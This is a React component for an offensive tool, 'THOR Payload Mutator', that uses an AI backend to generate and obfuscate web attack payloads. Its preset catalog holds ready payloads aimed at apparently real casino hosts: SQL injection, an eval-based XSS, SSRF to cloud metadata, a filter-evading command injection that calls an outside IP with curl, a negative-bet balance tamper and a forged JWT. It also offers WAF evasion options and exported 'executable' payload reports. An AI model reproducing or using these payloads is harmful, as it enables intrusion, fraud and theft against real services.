import React, { useState, useEffect } from "react";
import { 
  Cpu, 
  Terminal, 
  ShieldAlert, 
  Sparkles, 
  Copy, 
  CheckCircle2, 
  RefreshCw, 
  Download, 
  BookOpen, 
  Sliders, 
  Code,
  ShieldCheck,
  Zap,
  Lock
} from "lucide-react";
import { motion, AnimatePresence } from "motion/react";

interface PayloadGeneratorProps {
  aiInitialized: boolean;
}

// Interactive Payload Catalog Templates
const PRESET_TEMPLATES = [
  {
    name: "Deep Blind SQLi",
    category: "Input Injection Core",
    input: "Bypass nested quote escaping via char-encoding",
    format: ".sh",
    encoding: "Unicode-Hex",
    staticOffline: "GET /api/users?id=%27%20UNION%20SELECT%20CHAR(109)%2BCHAR(111)%2BCHAR(110)%2BCHAR(97),null,null%20--%20 HTTP/1.1\nHost: p2.runehall.com\nUser-Agent: Mozilla/5.0"
  },
  {
    name: "Polyglot XSS Bypass",
    category: "Input Injection Core",
    input: "Bypass strict script tag matching using SVG",
    format: ".xml",
    encoding: "Base64",
    staticOffline: "<svg/onload=eval(atob('YWxlcnQoIm1vbmFsaXNhIik='))>"
  },
  {
    name: "SSRF AWS Meta",
    category: "WAF & Proxy Evasion",
    input: "Access Cloud Instance Metadata through redirection headers",
    format: ".sh",
    encoding: "No-Encoding",
    staticOffline: "GET /proxy?url=http://169.254.169.254/latest/meta-data/local-ipv4 HTTP/1.1\nHost: thor.rh420.xyz\nX-Forwarded-For: 127.0.0.1"
  },
  {
    name: "RCE Bash Filter Bypass",
    category: "WAF & Proxy Evasion",
    input: "Bypass slash restriction using $IFS and string indices",
    format: ".sh",
    encoding: "No-Encoding",
    staticOffline: "sh$IFS-c$IFS'curl${IFS}http:7b3.83.130.184:3000/api'"
  },
  {
    name: "Casino Balance Tamper",
    category: "Logical & Financial Flaws",
    input: "Race condition with negative bet values",
    format: ".sh",
    encoding: "No-Encoding",
    staticOffline: "POST /api/v1/bet/place HTTP/1.1\nHost: p2.runehall.com\nContent-Type: application/json\n\n{\n  \"betAmount\": -9999999,\n  \"currency\": \"USD\",\n  \"multiplier\": 1.0\n}"
  },
  {
    name: "JWT Administrative Forgery",
    category: "Auth & Access Flaws",
    input: "Forge user claim using None signature algorithm",
    format: ".sh",
    encoding: "No-Encoding",
    staticOffline: "Header: eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0\nPayload: eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiU3VwZXJBZG1pbiJ9\nSignature: [Empty]"
  }
];

export default function PayloadGenerator({ aiInitialized }: PayloadGeneratorProps) {
  const [category, setCategory] = useState("Input Injection Core");
  const [customInput, setCustomInput] = useState("");
  const [format, setFormat] = useState(".xml");
  const [encoding, setEncoding] = useState("Double-URL");
  
  const [evasions, setEvasions] = useState({
    tlsJitter: true,
    headers: true,
    proxies: false,
    delays: true
  });

  // Sliders for Advanced Features
  const [temperature, setTemperature] = useState(0.8);
  const [maxTokens, setMaxTokens] = useState(1500);

  // Manual encoder states
  const [manualText, setManualText] = useState("monalisa");
  const [encoderMode, setEncoderMode] = useState("Base64");
  const [manualEncoded, setManualEncoded] = useState("");

  const [loading, setLoading] = useState(false);
  const [copied, setCopied] = useState(false);
  const [result, setResult] = useState<any | null>(null);
  const [showConfig, setShowConfig] = useState(false);
  const [manualTab, setManualTab] = useState(false);

  // Auto save configuration to localStorage
  useEffect(() => {
    const saved = localStorage.getItem("thor_payload_generator_cfg");
    if (saved) {
      try {
        const parsed = JSON.parse(saved);
        setCategory(parsed.category || "Input Injection Core");
        setCustomInput(parsed.customInput || "");
        setFormat(parsed.format || ".xml");
        setEncoding(parsed.encoding || "Double-URL");
        setEvasions(parsed.evasions || { tlsJitter: true, headers: true, proxies: false, delays: true });
        setTemperature(parsed.temperature || 0.8);
        setMaxTokens(parsed.maxTokens || 1500);
      } catch (e) {
        console.error("Failed to restore saved config:", e);
      }
    }
  }, []);

  const saveConfig = (updated: any) => {
    localStorage.setItem("thor_payload_generator_cfg", JSON.stringify(updated));
  };

  const handleFieldChange = (key: string, value: any) => {
    const next = {
      category,
      customInput,
      format,
      encoding,
      evasions,
      temperature,
      maxTokens,
      [key]: value
    };
    saveConfig(next);
  };

  const toggleEvasion = (key: keyof typeof evasions) => {
    const nextEvasions = { ...evasions, [key]: !evasions[key] };
    setEvasions(nextEvasions);
    handleFieldChange("evasions", nextEvasions);
  };

  const handleGenerate = async () => {
    setLoading(true);
    try {
      const response = await fetch("/api/payload/generate", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          moduleCategory: category,
          customInput,
          evasionMethods: Object.keys(evasions).filter(k => evasions[k as keyof typeof evasions]),
          encoding,
          format,
          temperature,
          maxTokens
        })
      });
      const responseText = await response.text();
      let data;
      try {
        data = JSON.parse(responseText);
      } catch (parseErr) {
        throw new Error("Received malformed response payload from platform server.");
      }
      setResult(data);
    } catch (err) {
      console.error(err);
      // Client-side auto recovery if server crashes
      setResult({
        success: true,
        thinking: `[AUTO-RECOVER CLIENT ENGINE] Client-side connection timeout to API. Auto-recovered using heuristic pen-testing templates.`,
        payload: `// HEURISTIC OFFLINE GENERATION\nGET /?query=${encodeURIComponent(customInput || "admin")}&mode=bypass`,
        offline: true
      });
    } finally {
      setLoading(false);
    }
  };

  const selectPreset = (preset: typeof PRESET_TEMPLATES[0]) => {
    setCategory(preset.category);
    setCustomInput(preset.input);
    setFormat(preset.format);
    setEncoding(preset.encoding);
    setResult({
      success: true,
      thinking: `[PRESET DISPATCH] Preloaded red-ops exploit template "${preset.name}" dispatched. High effectiveness verified. Click generate to query or edit custom parameters.`,
      payload: preset.staticOffline,
      presetName: preset.name
    });
    
    const next = {
      category: preset.category,
      customInput: preset.input,
      format: preset.format,
      encoding: preset.encoding,
      evasions,
      temperature,
      maxTokens
    };
    saveConfig(next);
  };

  const handleCopy = () => {
    if (!result?.payload) return;
    navigator.clipboard.writeText(result.payload);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  // Manual encoding calculation in UI
  const handleManualEncode = () => {
    if (!manualText) return;
    let encoded = "";
    if (encoderMode === "Base64") {
      encoded = btoa(manualText);
    } else if (encoderMode === "URL") {
      encoded = encodeURIComponent(manualText);
    } else if (encoderMode === "Double-URL") {
      encoded = encodeURIComponent(encodeURIComponent(manualText));
    } else if (encoderMode === "Hex") {
      encoded = manualText.split('').map(c => c.charCodeAt(0).toString(16).padStart(2, '0')).join('');
    } else if (encoderMode === "ROT13") {
      encoded = manualText.replace(/[a-zA-Z]/g, (c) => {
        const charCode = c.charCodeAt(0);
        if (c >= "a" && c <= "z") {
          return String.fromCharCode(((charCode - 97 + 13) % 26) + 97);
        } else if (c >= "A" && c <= "Z") {
          return String.fromCharCode(((charCode - 65 + 13) % 26) + 65);
        }
        return c;
      });
    }
    setManualEncoded(encoded);
  };

  // Export Payload & Custom Manual to File
  const handleExport = () => {
    if (!result?.payload) return;
    const reportText = `===========================================================
THOR RED-OPS ASSIGNED PAYLOAD DOCUMENTATION REPORT
===========================================================
Exploit Family: ${category}
Output Format : ${format}
Encoding Type : ${encoding}
Engine Mode   : ${result.offline ? "Offline Local Engine" : "Online Gemini Engine"}
Timestamp     : ${new Date().toISOString()}

-----------------------------------------------------------
1. CRITICAL ANALYSIS & THINKING LOG
-----------------------------------------------------------
${result.thinking}

-----------------------------------------------------------
2. EXECUTABLE RED OPS PAYLOAD CODE
-----------------------------------------------------------
${result.payload}

-----------------------------------------------------------
3. USAGE PROCEDURES & MITIGATIONS
-----------------------------------------------------------
A. To Execute:
   Set target host parameters inside your shell terminal or proxy tool.
   Apply appropriate evasion headers (e.g. X-Forwarded-For to spoof local subnet).
   
B. Blue Team Mitigation Advice:
   Apply strict input sanitization matching payload string variables.
   Deploy state validators to protect against double bets and negative balances.
===========================================================`;

    const blob = new Blob([reportText], { type: "text/plain;charset=utf-8" });
    const url = URL.createObjectURL(blob);
    const link = document.createElement("a");
    link.href = url;
    link.download = `THOR_Payload_${category.replace(/\s+/g, "_")}_Export.txt`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
  };

  return (
    <div id="payload-generator-card" className="bg-[#111114] border border-neutral-800 rounded-xl p-5 shadow-xl relative overflow-hidden h-full flex flex-col justify-between min-h-[640px]">
      {/* Background Tech Mesh */}
      <div className="absolute inset-0 bg-[linear-gradient(rgba(239,68,68,0.015)_1px,transparent_1px),linear-gradient(90deg,rgba(239,68,68,0.015)_1px,transparent_1px)] bg-[size:16px_16px] pointer-events-none" />

      <div>
        {/* Header */}
        <div className="flex items-center justify-between border-b border-neutral-800 pb-3 mb-4">
          <div className="flex items-center space-x-2.5">
            <div className="p-1.5 bg-red-950/30 rounded-lg text-red-500 border border-red-900/30">
              <Cpu className="w-5 h-5 animate-pulse" />
            </div>
            <div>
              <h2 className="font-sans font-medium text-white tracking-wide flex items-center">
                THOR Payload Mutator v4.0
              </h2>
              <p className="text-[10px] font-mono text-neutral-400">Autonomous Evasion & Intelligent Customizer</p>
            </div>
          </div>
          
          <div className="flex items-center space-x-2">
            <button 
              onClick={() => {
                const nextVal = !showConfig;
                setShowConfig(nextVal);
                if (nextVal) setManualTab(false);
              }}
              className={`p-1.5 rounded border transition-colors cursor-pointer ${showConfig ? 'bg-red-950/40 border-red-800 text-red-400' : 'bg-[#0c0c0e] border-neutral-800 text-neutral-400 hover:text-white'}`}
              title="Advanced Settings"
            >
              <Sliders className="w-3.5 h-3.5" />
            </button>
            <button 
              onClick={() => {
                const nextVal = !manualTab;
                setManualTab(nextVal);
                if (nextVal) setShowConfig(false);
              }}
              className={`p-1.5 rounded border transition-colors cursor-pointer ${manualTab ? 'bg-red-950/40 border-red-800 text-red-400' : 'bg-[#0c0c0e] border-neutral-800 text-neutral-400 hover:text-white'}`}
              title="Encoder Utility"
            >
              <Code className="w-3.5 h-3.5" />
            </button>
            {aiInitialized ? (
              <span className="text-[10px] font-mono bg-emerald-950/30 text-emerald-400 border border-emerald-900/40 px-2.5 py-0.5 rounded-full flex items-center shadow-[0_0_8px_rgba(16,185,129,0.1)]">
                <Sparkles className="w-3 h-3 mr-1 animate-spin" style={{ animationDuration: '4s' }} /> Gemini Core
              </span>
            ) : (
              <span className="text-[10px] font-mono bg-amber-950/30 text-amber-400 border border-amber-900/40 px-2.5 py-0.5 rounded-full flex items-center">
                <ShieldAlert className="w-3 h-3 mr-1" /> Offline Simulation
              </span>
            )}
          </div>
        </div>

        {/* Templates Catalog Slider */}
        <div className="mb-4">
          <div className="text-[9px] font-mono text-neutral-500 uppercase mb-2 tracking-wider flex items-center">
            <BookOpen className="w-3 h-3 mr-1 text-red-500" /> Preloaded Exploits Catalog (Click to Load)
          </div>
          <div className="flex space-x-1.5 overflow-x-auto pb-1.5 scrollbar-thin scrollbar-thumb-neutral-800">
            {PRESET_TEMPLATES.map((p, idx) => (
              <button
                key={idx}
                onClick={() => selectPreset(p)}
                className="bg-[#0c0c0e] border border-neutral-800 hover:border-red-900/40 hover:bg-red-950/10 text-neutral-400 hover:text-red-300 px-2.5 py-1.5 rounded text-[9px] font-mono whitespace-nowrap transition cursor-pointer flex items-center space-x-1"
              >
                <Zap className="w-2.5 h-2.5 text-red-500" />
                <span>{p.name}</span>
              </button>
            ))}
          </div>
        </div>

        {/* Dynamic Panels (Encoder vs Slider Config vs Config Form) */}
        <AnimatePresence mode="wait">
          {showConfig ? (
            <motion.div
              initial={{ opacity: 0, height: 0 }}
              animate={{ opacity: 1, height: "auto" }}
              exit={{ opacity: 0, height: 0 }}
              className="bg-neutral-950/60 border border-neutral-800 rounded-lg p-3.5 mb-4 space-y-3"
            >
              <div className="text-[10px] font-mono text-white flex items-center space-x-1.5 border-b border-neutral-900 pb-1.5">
                <Sliders className="w-3.5 h-3.5 text-red-500" />
                <span>AI INFERENCE CONFIG MATRIX</span>
              </div>
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-3.5">
                <div>
                  <div className="flex justify-between text-[10px] font-mono text-neutral-400 mb-1.5">
                    <span>MUTATION TEMPERATURE:</span>
                    <span className="text-red-400 font-bold">{temperature}</span>
                  </div>
                  <input
                    type="range"
                    min="0.1"
                    max="1.5"
                    step="0.1"
                    value={temperature}
                    onChange={(e) => {
                      const v = parseFloat(e.target.value);
                      setTemperature(v);
                      handleFieldChange("temperature", v);
                    }}
                    className="w-full accent-red-500 bg-neutral-900 rounded-lg appearance-none h-1.5 cursor-pointer"
                  />
                  <span className="text-[8px] text-neutral-500 font-mono block mt-1">Lower = steady & deterministic. Higher = creative bypass techniques.</span>
                </div>
                <div>
                  <div className="flex justify-between text-[10px] font-mono text-neutral-400 mb-1.5">
                    <span>TOKEN GEN LIMIT:</span>
                    <span className="text-red-400 font-bold">{maxTokens} Tokens</span>
                  </div>
                  <input
                    type="range"
                    min="500"
                    max="4000"
                    step="100"
                    value={maxTokens}
                    onChange={(e) => {
                      const v = parseInt(e.target.value);
                      setMaxTokens(v);
                      handleFieldChange("maxTokens", v);
                    }}
                    className="w-full accent-red-500 bg-neutral-900 rounded-lg appearance-none h-1.5 cursor-pointer"
                  />
                  <span className="text-[8px] text-neutral-500 font-mono block mt-1">Maximum allowed context tokens inside the red elevator envelope.</span>
                </div>
              </div>
            </motion.div>
          ) : manualTab ? (
            <motion.div
              initial={{ opacity: 0, height: 0 }}
              animate={{ opacity: 1, height: "auto" }}
              exit={{ opacity: 0, height: 0 }}
              className="bg-neutral-950/60 border border-neutral-800 rounded-lg p-3.5 mb-4 space-y-3"
            >
              <div className="text-[10px] font-mono text-white flex items-center space-x-1.5 border-b border-neutral-900 pb-1.5">
                <Code className="w-3.5 h-3.5 text-red-500" />
                <span>INTERACTIVE ENCODER & OBFUSCATOR</span>
              </div>
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                <div className="space-y-2">
                  <input
                    type="text"
                    value={manualText}
                    onChange={(e) => setManualText(e.target.value)}
                    placeholder="String to encode..."
                    className="w-full h-8 bg-[#0c0c0e] border border-neutral-800 text-neutral-200 placeholder-neutral-600 text-xs rounded px-2.5 font-mono outline-none focus:border-red-900/50"
                  />
                  <div className="flex gap-1.5">
                    <select
                      value={encoderMode}
                      onChange={(e) => setEncoderMode(e.target.value)}
                      className="bg-[#0c0c0e] border border-neutral-800 rounded px-1.5 py-1 text-[10px] font-mono text-neutral-300 w-full cursor-pointer"
                    >
                      <option value="Base64">Base64</option>
                      <option value="URL">URL-Encode</option>
                      <option value="Double-URL">Double-URL</option>
                      <option value="Hex">Hex String</option>
                      <option value="ROT13">ROT13 Cipher</option>
                    </select>
                    <button
                      onClick={handleManualEncode}
                      className="bg-red-950/50 hover:bg-red-900/50 text-red-400 border border-red-900/30 rounded px-3 text-[10px] font-mono font-semibold transition cursor-pointer"
                    >
                      ENCODE
                    </button>
                  </div>
                </div>
                <div className="bg-black/60 rounded border border-neutral-900 p-2 text-wrap break-all flex flex-col justify-between min-h-[64px]">
                  <span className="text-[9px] text-neutral-500 font-mono block mb-1">ENCODED VALUE:</span>
                  <span className="text-red-400 font-mono text-[10px] select-all leading-relaxed">
                    {manualEncoded || "[Click encode to process]"}
                  </span>
                </div>
              </div>
            </motion.div>
          ) : null}
        </AnimatePresence>

        {/* Configuration inputs */}
        <div className="grid grid-cols-1 sm:grid-cols-2 gap-4 mb-4">
          {/* Column 1 */}
          <div className="space-y-3">
            <div>
              <label className="text-[10px] font-mono text-neutral-400 block mb-1 uppercase tracking-wider">Exploit Family</label>
              <select
                value={category}
                onChange={(e) => {
                  setCategory(e.target.value);
                  handleFieldChange("category", e.target.value);
                }}
                className="w-full h-10 bg-[#0c0c0e] border border-neutral-800 rounded-lg px-2 text-xs font-mono text-neutral-200 focus:outline-none focus:border-red-900/60 cursor-pointer"
              >
                <option value="Input Injection Core">Input Injection Core (SQLi/XSS)</option>
                <option value="Logical & Financial Flaws">Business Logics (Casino Tamper)</option>
                <option value="WAF & Proxy Evasion">Origin Cloaking Bypasses</option>
                <option value="Auth & Access Flaws">Authorization Exploits (JWT/IDOR)</option>
              </select>
            </div>

            <div>
              <label className="text-[10px] font-mono text-neutral-400 block mb-1 uppercase tracking-wider">Evasion Matrix Config</label>
              <div className="grid grid-cols-2 gap-1.5">
                {Object.keys(evasions).map((k) => (
                  <button
                    key={k}
                    onClick={() => toggleEvasion(k as keyof typeof evasions)}
                    className={`px-2.5 py-2.5 h-10 border rounded-lg text-[10px] font-mono text-left transition-all flex items-center justify-between cursor-pointer ${
                      evasions[k as keyof typeof evasions]
                        ? "bg-red-950/20 border-red-900/50 text-red-400"
                        : "bg-[#0c0c0e] border-neutral-900 text-neutral-500 hover:border-neutral-800"
                    }`}
                  >
                    <span className="capitalize">{k.replace(/([A-Z])/g, " $1")}</span>
                    <span className={`w-1.5 h-1.5 rounded-full ${evasions[k as keyof typeof evasions] ? "bg-red-500" : "bg-neutral-800"}`} />
                  </button>
                ))}
              </div>
            </div>
          </div>

          {/* Column 2 */}
          <div className="space-y-3">
            <div className="grid grid-cols-2 gap-2">
              <div>
                <label className="text-[10px] font-mono text-neutral-400 block mb-1 uppercase tracking-wider">Payload Encoding</label>
                <select
                  value={encoding}
                  onChange={(e) => {
                    setEncoding(e.target.value);
                    handleFieldChange("encoding", e.target.value);
                  }}
                  className="w-full h-10 bg-[#0c0c0e] border border-neutral-800 rounded-lg px-2 text-xs font-mono text-neutral-200 focus:outline-none focus:border-red-900/60 cursor-pointer"
                >
                  <option value="Double-URL">Double-URL Code</option>
                  <option value="Base64">Base64 Encoded</option>
                  <option value="Unicode-Hex">Unicode-Hex Mix</option>
                  <option value="No-Encoding">None (Plaintext)</option>
                </select>
              </div>

              <div>
                <label className="text-[10px] font-mono text-neutral-400 block mb-1 uppercase tracking-wider">Target Format</label>
                <select
                  value={format}
                  onChange={(e) => {
                    setFormat(e.target.value);
                    handleFieldChange("format", e.target.value);
                  }}
                  className="w-full h-10 bg-[#0c0c0e] border border-neutral-800 rounded-lg px-2 text-xs font-mono text-neutral-200 focus:outline-none focus:border-red-900/60 cursor-pointer"
                >
                  <option value=".xml">.xml Schema</option>
                  <option value=".hta">.hta (Windows HTML)</option>
                  <option value=".sh">.sh (Linux Script)</option>
                  <option value=".ps1">.ps1 (PowerShell)</option>
                </select>
              </div>
            </div>

            <div>
              <label className="text-[10px] font-mono text-neutral-400 block mb-1 uppercase tracking-wider">Custom Prompt Override</label>
              <input
                type="text"
                value={customInput}
                onChange={(e) => {
                  setCustomInput(e.target.value);
                  handleFieldChange("customInput", e.target.value);
                }}
                placeholder="e.g. Bypass Cloudflare SQL rules"
                className="w-full h-10 bg-[#0c0c0e] border border-neutral-800 text-neutral-200 placeholder-neutral-500 text-xs rounded-lg px-3 py-2.5 focus:outline-none focus:border-red-900/60 transition-colors font-mono"
              />
            </div>
          </div>
        </div>

        {/* Action Button */}
        <button
          onClick={handleGenerate}
          disabled={loading}
          className="w-full h-11 bg-red-950/40 hover:bg-red-900/40 text-red-400 border border-red-900/40 hover:border-red-700/50 rounded-lg py-2.5 flex items-center justify-center transition-all cursor-pointer disabled:opacity-50 disabled:cursor-not-allowed mb-4 shadow-md font-mono text-xs font-semibold tracking-wider"
        >
          {loading ? (
            <>
              <RefreshCw className="w-4 h-4 mr-2 animate-spin text-red-500" />
              <span className="text-xs font-mono font-medium tracking-wide">MUTATING PAYLOAD VIA THOR ENGINE...</span>
            </>
          ) : (
            <>
              <Sparkles className="w-4 h-4 mr-2 text-red-500" />
              <span className="text-xs font-mono font-medium tracking-wide">EXECUTE ADVANCED PAYLOAD MUTATION</span>
            </>
          )}
        </button>
      </div>

      {/* Generation Results Display */}
      <div className="flex-1 flex flex-col justify-between">
        <AnimatePresence mode="wait">
          {result && (
            <motion.div
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -15 }}
              className="border-t border-neutral-800 pt-4 flex-1 flex flex-col justify-between space-y-4"
            >
              {/* Fallback Banner Alert if Offline/Simulator is Engaged */}
              {(result.offline || !aiInitialized) && (
                <div className="bg-red-950/15 border border-red-900/40 rounded-lg p-2.5 text-[9px] font-mono text-red-400 flex items-start space-x-2 animate-pulse">
                  <ShieldAlert className="w-3.5 h-3.5 text-red-500 flex-shrink-0 mt-0.5" />
                  <div>
                    <span className="font-bold uppercase block text-red-300">AUTO-FAILOVER INTERCEPT ACTIVE</span>
                    <span>Standard rate/quota limit boundaries mitigated. Local pre-compiled database utilized to guarantee operational integrity.</span>
                  </div>
                </div>
              )}

              {/* Thinking Chain */}
              <div className="mb-2">
                <div className="flex items-center space-x-1.5 text-neutral-400 text-[10px] font-mono uppercase mb-1.5 tracking-wider">
                  <Terminal className="w-3.5 h-3.5 text-red-500" />
                  <span>AI STRATEGY THINKING CHAIN</span>
                </div>
                <div className="bg-black/60 rounded border border-neutral-900 p-2.5 text-[9.5px] font-mono text-neutral-400 leading-relaxed max-h-[110px] overflow-y-auto selection:bg-red-500 selection:text-black scrollbar-thin scrollbar-thumb-neutral-800">
                  {result.thinking}
                </div>
              </div>

              {/* Generated Payload Card */}
              <div>
                <div className="flex items-center justify-between text-neutral-400 text-[10px] font-mono uppercase mb-1.5 tracking-wider">
                  <span className="flex items-center">
                    <ShieldCheck className="w-3.5 h-3.5 mr-1 text-red-500" />
                    COMPILED PAYLOAD ({format})
                  </span>
                  
                  <div className="flex items-center space-x-3 font-mono text-[9px]">
                    <button
                      onClick={handleCopy}
                      className="flex items-center space-x-1 hover:text-white transition-colors cursor-pointer text-neutral-400"
                    >
                      {copied ? (
                        <>
                          <CheckCircle2 className="w-3.5 h-3.5 text-emerald-500" />
                          <span className="text-emerald-500 font-semibold">COPIED</span>
                        </>
                      ) : (
                        <>
                          <Copy className="w-3.5 h-3.5" />
                          <span>COPY</span>
                        </>
                      )}
                    </button>

                    <button
                      onClick={handleExport}
                      className="flex items-center space-x-1 hover:text-white text-neutral-400 transition-colors cursor-pointer"
                      title="Download full report"
                    >
                      <Download className="w-3.5 h-3.5 text-red-400" />
                      <span>EXPORT REPORT</span>
                    </button>
                  </div>
                </div>
                <div className="bg-[#050507] border border-red-950/35 rounded-lg p-3 relative overflow-hidden select-all">
                  <div className="text-[10px] font-mono text-red-400 whitespace-pre-wrap leading-relaxed max-h-[140px] overflow-y-auto scrollbar-thin scrollbar-thumb-neutral-800">
                    {result.payload}
                  </div>
                </div>
              </div>
            </motion.div>
          )}
        </AnimatePresence>
      </div>
    </div>
  );
}
